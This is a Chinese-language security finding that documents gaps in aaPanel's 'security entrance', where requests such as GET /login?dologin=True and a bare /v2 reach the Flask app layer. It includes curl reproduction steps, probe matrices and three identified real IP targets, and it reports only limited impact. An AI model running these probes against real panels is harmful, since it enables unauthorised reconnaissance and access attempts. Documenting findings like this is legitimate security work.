# aaPanel 安全入口（entrance）覆盖缺口：方法 × 参数键 × 路径形态三个维度

> 已合并三个独立实例：① HTTPS 非标端口 209.236.112.246:1024（task#211/finding 3970）；② HTTP 7800 38.247.64.220:7800（task#242，/login?dologin 维度 + 本次补全 /v2 路径形态矩阵与编码变体）；③ HTTPS 非标端口 43.242.201.35:9170（task#222/finding 4065，首次公开 /v2 会话 Cookie 维度）。

## 1. 适用面与原理

aaPanel（宝塔面板**国际版**，非 1Panel、非宝塔国内版）启用「安全入口 (security entrance)」后，未携带 entrance 路径的请求被入口层统一改写成同一个 nginx 兜底 404（本例 404 / 138B / md5 `7389d931c86b3d7bb6b8af46d8c4172b`，三实例字节级一致）。

该入口层的覆盖存在**三个维度的盲区**（方法 / 参数键 / 路径形态），任一处漏网即零凭据抵达 Flask 应用层：

| 维度 | 请求 | 响应 | 含义 |
|---|---|---|---|
| 方法 | `POST /login?dologin=True` | `404 / 138B`，与随机路径基线逐字节同 md5 | 被入口层拦住 |
| 方法 | `HEAD /login?dologin=True` | `302 / 0B`，与 GET 同 Location/Content-Type | 同样穿透 |
| **参数 + 方法** | `GET /login?dologin=True` | `302 / 199B / Location: /login`，Werkzeug `Redirecting...` 模板 | **穿透到 Python(Werkzeug/Flask) 应用层** |
| 参数 | `GET /login`（裸路径） | `404 / 138B`，同基线 md5 | 被入口层拦 |
| 参数 | `GET /login?zz=1 / ?a=b / ? / ?dologin_x=1 / ?doLogin=True` | 全部 `404 / 138B` | 只有精确键名 `dologin`（大小写敏感）才命中 |
| **路径形态** | `GET /v2`（无尾斜杠） | `308 / 245B / Location: http://<host>/v2/`，Werkzeug Redirecting + **真实会话 Cookie** | **同样穿透**（见 §6） |
| 路径形态 | `GET /v2/`（带尾斜杠） | `404 / 138B`，同基线 md5 | 被入口层拦 |
| 落点 | `GET /login`（302 落点） | `404 / 138B`，同基线 md5 | 落点又被入口层打回 ⇒ 自指死循环 |

参数取值无关：`?dologin`（无值）、`?dologin=`（空值）、`?dologin=True/true/1/True/TRUE/False/0/no` 全都是 302；`?dologin=True&dologin=False` 取首值也 302；追加 `?dologin=True&zz=1` 仍 302。判定只看键存在。

结论：入口层对 `/login` 的覆盖只对「无参数」与「POST」形态生效，`GET + 精确键 dologin` 零凭据即可抵达 aaPanel 的 Python 应用层；路径层面 `/v2`（无尾斜杠）同样是漏网形态。

危害上限（三实例一致）：302 落点 `/login` 自身被入口层 404，形成自指死循环，**未取得登录页、未取得凭据验证面、未取得有效身份**；`/v2` 虽下发真实应用层会话 Cookie，但回放后 `/v2/` 仍被兜底 404，止于「应用层可达 + 匿名会话可签发」。所以定级 low —— 价值是"入口防护按 方法 × 参数 × 路径形态存在盲区 + 应用层真实可达"这条接地判据，是后续找 entrance 路径、做口令审计、匹配 CVE（如 CVE-2025-12914 /database?action=GetDatabaseAccess、CVE-2026-29858 文件路径校验）的接地情报。

## 2. 前置条件

- 目标 aaPanel 开启安全入口，裸根路径返回统一 404（本例 138B）
- 直连源站：`curl -k --noproxy '*' --path-as-is`
  - `-k`：面板证书常与 IP 不匹配（HTTP 端口不需要，但无害）
  - `--noproxy '*'`：走本机/平台 mitm 代理对高位端口常见 TLS EOF，会把阳性判成阴性
  - `--path-as-is`：防止 curl 自行规范化路径（`/./login`、`//login` 这类归一化测试必须要它）
- 零 Cookie / 零 Authorization / 零口令，全程只读 GET/HEAD
- 串行 ≥1.6s，不要并发

## 3. 复现步骤（六步，缺一不可）

### ① 阴性基线：先锚死入口层在位

```bash
B='http://<panel_ip>:<port>'      # 或 https://<panel_ip>:<port>
curl -sk --noproxy '*' --path-as-is -o /dev/null -w 'root %{http_code} %{size_download}\n' "$B/"
curl -sk --noproxy '*' --path-as-is -o /dev/null -w 'rand %{http_code} %{size_download}\n' "$B/zq9x7k2m4p"
curl -sk --noproxy '*' --path-as-is "$B/"              | md5sum
curl -sk --noproxy '*' --path-as-is "$B/zq9x7k2m4p"    | md5sum
```

判据：根路径与随机串**状态码 + 字节数 + md5 三者全同**（本例 404 / 138B / `7389d931c86b…`）⇒ 入口层统一改写，不是站点真没这些文件。

### ② 阳性对照：证明 nginx 是活的、入口层只对非静态路径兜底

```bash
curl -sk --noproxy '*' --path-as-is -o /dev/null -w 'static %{http_code} %{size_download}\n' \
  "$B/static/js/index.js"        # 期望 200 / 大字节数 / application/javascript
```

### ③ 参数维度对照：证明是「精确键」而不是任意查询串旁路

```bash
for q in '' '?zz=1' '?a=b' '?' '?dologin_x=1' '?doLogin=True'; do
  curl -sk --noproxy '*' --path-as-is -o /dev/null -w "$q -> %{http_code} %{size_download}\n" "$B/login$q"
done
# 期望：全部 404 / 138B；仅 dologin 系列（任意取值）为 302 / 199B
```

### ④ 方法对照：同路径 POST 应被入口层打回

```bash
curl -sk --noproxy '*' --path-as-is -X POST --data '' \
  -o /tmp/post.html -w 'POST %{http_code} %{size_download}\n' \
  "$B/login?dologin=True"
md5sum /tmp/post.html      # 期望 404 / 138B，且 md5 与 ① 的基线逐字节相同
```

### ⑤ 主判据：GET 穿透 + 落点复核

```bash
curl -sk --noproxy '*' --path-as-is -D /tmp/hdr.txt -o /tmp/get.html \
  -w 'GET %{http_code} %{size_download} LOC=%{redirect_url}\n' \
  "$B/login?dologin=True"
head -c 250 /tmp/get.html

curl -sk --noproxy '*' --path-as-is -o /dev/null -w 'login %{http_code} %{size_download}\n' "$B/login"
```

判据（三条同时满足才算成立）：

1. `302` + `Location: /login`；
2. 正文是 Werkzeug 标准模板：`<!doctype html><html lang=en><title>Redirecting...</title><h1>Redirecting...</h1><p>You should be redirected automatically to the target URL: <a href="/login">/login</a>`（本例 199B）；
3. 响应头 `content-type: text/html; charset=utf-8`（Flask 风格）。

**为什么能排除 nginx 层 rewrite**：nginx 原生重定向模板是 `<html><head><title>302 Found</title>...<hr><center>nginx</center>`，与 Werkzeug 的 `Redirecting...` 模板逐字不同。同机可直接取一份 nginx 301 做对照（例如 `GET /static/vite` → `301 / 162B / md5=4f8e702c…`）。

落点复核：若 `/login` 仍 404/138B 同基线 md5 ⇒ 自指死循环，止步于判据；若返回 200 表单或 Set-Cookie ⇒ 危害升级，可继续做凭据验证面评估（须遵守口令测试配额）。

### ⑥ 路径形态维度：裸 `/v2`（无尾斜杠）穿透并签发会话

```bash
curl -sk --noproxy '*' --path-as-is -c jar.txt -D hdr.txt \
  -o body.txt -w 'v2 %{http_code} %{size_download} LOC=%{redirect_url}\n' "$B/v2"
grep -iE '^(set-cookie|x-frame-options):' hdr.txt
curl -sk --noproxy '*' --path-as-is -o /dev/null -w 'v2slash %{http_code} %{size_download}\n' "$B/v2/"   # 期望 404 / 138B 同基线
curl -sk --noproxy '*' --path-as-is -b jar.txt -o /dev/null -w 'replay %{http_code}\n' "$B/v2/"          # 期望仍 404
```

实例三实测（43.242.201.35:9170）：
```
GET /v2  → 308 | 245B | md5=6371b63fbb8f1a7f89baeb206122e1cd
           Location: http://43.242.201.35:9170/v2/        ← http:// 说明应用层不知道自己在 TLS 反向代理后
           Content-Type: text/html; charset=utf-8，正文 Werkzeug Redirecting 模板
           Set-Cookie: <32位hex 会话名>=<uuid>.<27字符签名>; Expires=+1d; Secure; HttpOnly; Path=/; SameSite=Lax
           X-Frame-Options: SAMEORIGIN
GET /v2/ → 404 | 138B | 与基线同 md5（带尾斜杠反被入口层兜底）
GET /v2?dologin=True → 308 | 271B（该路径本身已穿透，dologin 不起作用）
回放 Set-Cookie 访问 /v2/ → 404 | 138B，set-cookie 计数 0
```
判据：`308` 的正文是 Werkzeug 模板（不是 nginx 原生 308/301 模板）+ 响应带 `Set-Cookie`（真实应用层会话，有签名后缀与 Secure/HttpOnly/SameSite）⇒ 已穿透入口层。**这证明入口层是按路径逐条比对的，路径形态（有无尾斜杠）也是覆盖维度。**

#### 6.1 实例二（http://38.247.64.220:7800）的路径形态矩阵与危害边界

同为 HTTP 明文端口时 Cookie **无 Secure 标志**，其余形态一致（2026-11-13 16:26–16:31 UTC，38 发只读 GET，串行 1.7s）：

```
GET /            → 404 | 138B | md5=7389d931c86b3d7bb6b8af46d8c4172b   （基线）
GET /static/js/index.js → 200 | 126488B | md5=d67bc999a59663fc92f2803a5db8ae01（阳性对照）
GET /login?dologin=True → 302 | 199B | md5=280c34…                      （参数维度）
GET /v2          → 308 | 245B | md5=7bd9fda0d8afc5368159c7f50e37004e
                   Location: http://38.247.64.220:7800/v2/
                   Set-Cookie: <32位hex 恒定名>=<uuid>.<27字符签名>; Expires=+1d; HttpOnly; Path=/
                   （值每次不同：a878eb53… / f11fcb28… / 22b97334…；无 Secure，因端口为 http）
GET /v2?         → 308 | 245B | 同 md5
GET /v2?dologin=True → 308 | 271B | md5=8dfee89f7acb083349f9ffb7fb677d1d，Location: .../v2/?dologin=True
GET /v2/         → 404 | 138B | 同基线
```

边界与证否（全部回归基线，**不夸大**）：

| 请求 | 结果 |
|---|---|
| 回放该 Cookie → `GET /v2/` | `404 / 138B` 同基线（Cookie 不改变入口层判定） |
| 回放该 Cookie → `GET /v2/panel/public/get_public_config` | `404 / 138B` 同基线 |
| `GET /v2%2f` | `404 / 138B` 同基线 |
| `GET /v2%2fpanel/public/get_public_config` | `404 / 138B` 同基线 |
| `GET /v2%2f..%2fpanel%2fpublic%2fget_public_config` | `404 / 138B` 同基线 |
| 同批路径形态 13 条：`/apsess_<32hex>`（裸前缀无斜杠）、`/ajax`、`/files`、`/config`、`/database`、`/login`、`/public`、`/api`、`/panel`、`/v2/panel/public/get_public_config` 等 | 13/13 `404 / 138B` 同基线 |
| 静态扩展名规则：`/zz-random-9182.{js,css,ico,png,map,json,txt,xml}` | 8/8 `404 / 138B` 同基线（**不存在**「按扩展名放行」） |
| `/favicon.ico`、`/robots.txt`、`/manifest.json`、`/index.html`、`/zz-random-9182/` | 5/5 `404 / 138B` 同基线 |
| `GET /download`、`GET /download?filename=zz-random-9182`（有/无 Cookie） | 4/4 `404 / 138B` 同基线 ⇒ `/download` 不在放行清单，**面板任意文件下载原语排除** |

⇒ 未取得登录页、未取得面板 JSON、未取得任何有效身份；危害止于「入口防护覆盖盲区 + 应用层真实可达 / 匿名会话可签发」。

## 4. 危害边界与延伸

- 带 `dologin` 逐条补 5 条面板真实 API 路由（`/v2/panel/public/get_public_config`、`/ajax?action=CheckLogin`、`/files?path=/`、`/config?action=get_settings`、`/database?action=GetDatabaseAccess&Name=x`）→ 全部 404|138 同基线，说明入口层只放行 `/login` 这一条 Flask 路由，未见面板 JSON/401/403 特征错误串/Set-Cookie。
- `/v2/?dologin=True`、`/ajax?action=GetTaskCount&dologin=True`、`/files?path=/&dologin=True` → 全部 404|138 同基线 ⇒ 入口层**不是按 query 键全局放行**，而是按路径逐条比对；`/login` 与 `/v2` 是两条彼此独立的路径级盲区。
- `curl -sSL -c cj.txt -b cj.txt` → final=`/login`，num_redirects=1，最终 404|138 同 md5，cookie jar 为空；所有响应 `grep -c '^set-cookie'` 均为 0（实例一/二）。
- 延伸用法：拿到盲区后做 **方法 × 参数 × 路径形态 三维矩阵**（GET/POST/PUT/HEAD/OPTIONS × {/, /login, /login?dologin, /login?<其他键>, /ajax?action=..., 随机串} × {无尾斜杠, 带尾斜杠, `//x`, `/./x`}），每格 1 发、间隔 ≥1.6s。凡响应与 138B 基线不同（状态码/字节数/md5 任一不同）即为入口层未覆盖点。
- 路径归一化矩阵（实例三实测）：`//login?dologin=True` → 302|199（nginx 合并斜杠后仍命中）；`/login/?dologin=True` → 404|138；`/./login?dologin=True` → 404|138；`/login?dologin=True&zz=1` → 302|199。
- 变体矩阵（实例二实测）：`/login/?dologin=True`（尾斜杠）、`/login%3Fdologin=True`（编码问号）、`/Login?dologin=True`（大写 L）全部 404|138。
- 方法矩阵补充：`OPTIONS/PUT/DELETE` 同 URL → `500|0B text/plain`（入口层整体方法门禁，不是应用层信号）。
- Host / 转发头无关：`Host ∈ {localhost, 127.0.0.1, <同族域名>, zz-random.example}` 与 `X-Forwarded-For: 127.0.0.1`、`X-Real-Ip: 127.0.0.1` 均返回同 md5 的 302 ⇒ 不构成额外信任利用，也与 vhost 无关。

## 5. 失败原因速查

| 现象 | 原因 / 处理 |
|---|---|
| 全部 `000` / TLS handshake 失败 / EOF | 走了代理；`--noproxy '*'` 直连 + `-k` |
| GET 也 404/138B 且与基线同 md5 | 该版本/配置的 entrance 也覆盖了 GET，本条不适用 |
| 302 但正文是 `302 Found` + `nginx` 模板 | 是 nginx 层 rewrite，不是应用层，结论不成立 |
| 302 的 Location 不是 `/login`（如带 entrance 前缀） | 版本/配置差异，按实际 Location 复核，不要硬套 199B |
| 加了 `-L` 后看到 404，以为阴性 | 必须**不跟随**重定向，看原始 302 与响应体；跟随会拿到落点的入口层 404 |
| 用 `?dologin_x=1` / `?doLogin=True` 测不到 | 键名必须精确为小写 `dologin` |
| `POST /login?dologin=True` 返回 200 登录页 | 说明 entrance 对 POST 也没覆盖（或已拿到 entrance 路径），与本条形态不同 |
| `/v2` 返回 404 而非 308 | 该路径已被入口层覆盖，或版本不同（有的版本 `/v2` 直接 401/302 到登录页）——以「正文是否 Werkzeug 模板 + 是否带 Set-Cookie 签名会话」判定，不要只看状态码 |
| `/v2%2f` 也 308 | 编码变体同样穿透，说明入口层未做解码归一化 → 危害判定仍需看回放是否可达业务路由 |

## 6. 证伪条件

以下任一条成立即本条不成立：

1. `GET /login?dologin=True` 返回与随机串相同的 404/138B/同 md5（说明参数维度无缺口）；
2. 302 响应体是 nginx 原生模板或其它非 Werkzeug 家族页面（说明是前置层 rewrite，未进应用层）；
3. ①②的 POST/随机串对照看到非 138B 的响应（说明基线不成立，需重新校准入口层）；
4. `GET /v2` 返回 404/138B 同基线（说明路径形态维度在该实例无缺口）。